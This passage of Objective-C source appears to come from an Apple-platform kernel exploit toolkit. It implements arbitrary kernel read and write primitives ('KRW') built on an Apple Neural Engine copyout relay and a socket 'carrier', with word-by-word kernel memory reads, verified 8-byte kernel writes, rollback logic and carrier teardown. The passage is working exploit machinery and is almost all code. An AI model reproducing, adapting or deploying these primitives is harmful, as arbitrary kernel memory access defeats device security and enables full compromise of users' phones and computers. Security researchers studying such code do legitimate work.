    if (![self quiesceTransportWithTimeout:kActivationQuiesceTimeout
                                     error:&carrierError]) {
        NSError *closeError = nil;
        [self closeStableSocketCarrierWithError:&closeError];
        return [self fail:[NSString stringWithFormat:
            @"ANE stop failed: %@; socket cleanup: %@",
            carrierError.localizedDescription ?: @"unknown",
            closeError.localizedDescription ?: @"complete"]
                         code:99 error:error];
    }
    [self markStableSocketCarrierANEStopped];
    if (![self isStableSocketCarrierActive]) {
        return [self fail:@"socket primitive did not become active"
                         code:99 error:error];
    }
    [self selectRuntimePrimitives];
    [self emit:@"KRW carrier selected: socket"];
    return YES;
}

#pragma mark - Selected buffer dispatch

- (BOOL)aneReadAtAddress:(uint64_t)address
                    output:(void *)output
                      size:(size_t)size
                     error:(NSError **)error {
    if (size == 0) return YES;
    uint64_t end = 0;
    if (!output || !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !KRWIsCanonicalKernelAddress(end)) {
        return [self fail:@"ANE read received an invalid kernel range"
                         code:63 error:error];
    }

    // Compose arbitrary buffers from the fixed HOST_VM_INFO64 copyout relay.
    // Each 8-byte read restores the relay before returning. The caller's
    // target is never modified.
    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    while (remaining != 0) {
        uint64_t wordAddress = cursor & ~7ULL;
        uint64_t word = 0;
        if (![self aneRead64AtAddress:wordAddress value:&word error:error]) {
            return NO;
        }
        size_t wordOffset = (size_t)(cursor - wordAddress);
        size_t available = sizeof(word) - wordOffset;
        size_t amount = remaining < available ? remaining : available;
        memcpy(destination, (const uint8_t *)&word + wordOffset, amount);
        destination += amount;
        cursor += amount;
        remaining -= amount;
    }
    return YES;
}

- (BOOL)aneWriteAtAddress:(uint64_t)address
                      input:(const void *)input
                       size:(size_t)size
                      error:(NSError **)error {
    if (size == 0) return YES;
    uint64_t last = 0;
    if (!input || !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !KRWIsCanonicalKernelAddress(last)) {
        return [self fail:@"ANE write received an invalid kernel range"
                         code:71 error:error];
    }

    // Snapshot every aligned 8-byte word touched by the request and merge only
    // the caller's bytes. An 8-byte store cannot cross a 16 KiB page boundary.
    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"ANE write shadow is too large" code:73 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    uint64_t *originalWords = original.mutableBytes;
    uint64_t *desiredWords = desired.mutableBytes;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        if (![self aneRead64AtAddress:wordAddress
                             value:&originalWords[index]
                             error:error]) {
            return NO;
        }
        desiredWords[index] = originalWords[index];
    }
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (desiredWords[index] == originalWords[index]) continue;
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        [attempted addIndex:index];
        if (![self write64ExactAtAddress:wordAddress
                                   value:desiredWords[index]
                                   error:&operationError]) {
            operationOK = NO;
            break;
        }
        uint64_t observed = 0;
        if (![self aneRead64AtAddress:wordAddress value:&observed
                             error:&operationError] ||
            observed != desiredWords[index]) {
            if (!operationError) {
                operationError = [NSError errorWithDomain:KRWErrorDomain
                    code:74 userInfo:@{NSLocalizedDescriptionKey:
                        @"exact 8-byte verification mismatch"}];
            }
            operationOK = NO;
            break;
        }
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            NSError *oneError = nil;
            BOOL issued = [self write64ExactAtAddress:wordAddress
                                                value:originalWords[index]
                                                error:&oneError];
            uint64_t observed = 0;
            BOOL verified = issued &&
                [self aneRead64AtAddress:wordAddress value:&observed
                                error:&oneError] &&
                observed == originalWords[index];
            if (!verified) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        return [self fail:[NSString stringWithFormat:
            @"ANE write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"succeeded" : @"failed",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:75 error:error];
    }
    return YES;
}

- (BOOL)readAtAddress:(uint64_t)address
               output:(void *)output
                 size:(size_t)size
                error:(NSError **)error {
    if (!_primitives.read) {
        return [self fail:@"kernel read requested before activation"
                         code:99 error:error];
    }
    return _primitives.read(self, address, output, size, error);
}

- (BOOL)writeAtAddress:(uint64_t)address
                 input:(const void *)input
                  size:(size_t)size
                 error:(NSError **)error {
    if (!_primitives.write) {
        return [self fail:@"kernel write requested before activation"
                         code:99 error:error];
    }
    return _primitives.write(self, address, input, size, error);
}

- (BOOL)quiesceTransportWithTimeout:(NSTimeInterval)timeout
                              error:(NSError **)error {
    return [_transport drainPendingUnloadsWithTimeout:timeout error:error];
}

- (BOOL)endBulkSessionIfActiveWithError:(NSError **)error {
    // Socket setup and the demo can temporarily redirect the cache. Restore
    // both pointers before ANE stops or any carrier-owned resources close.
    return !_bulk.active || [self endBulkReadSessionWithError:error];
}

- (BOOL)teardownWithError:(NSError **)error {
    if (![self endBulkSessionIfActiveWithError:error]) return NO;
    if (_socket.active &&
        ![self closeStableSocketCarrierWithError:error]) return NO;
    _primitives = (KRWPrimitivePair){0};
    return YES;
}

@end
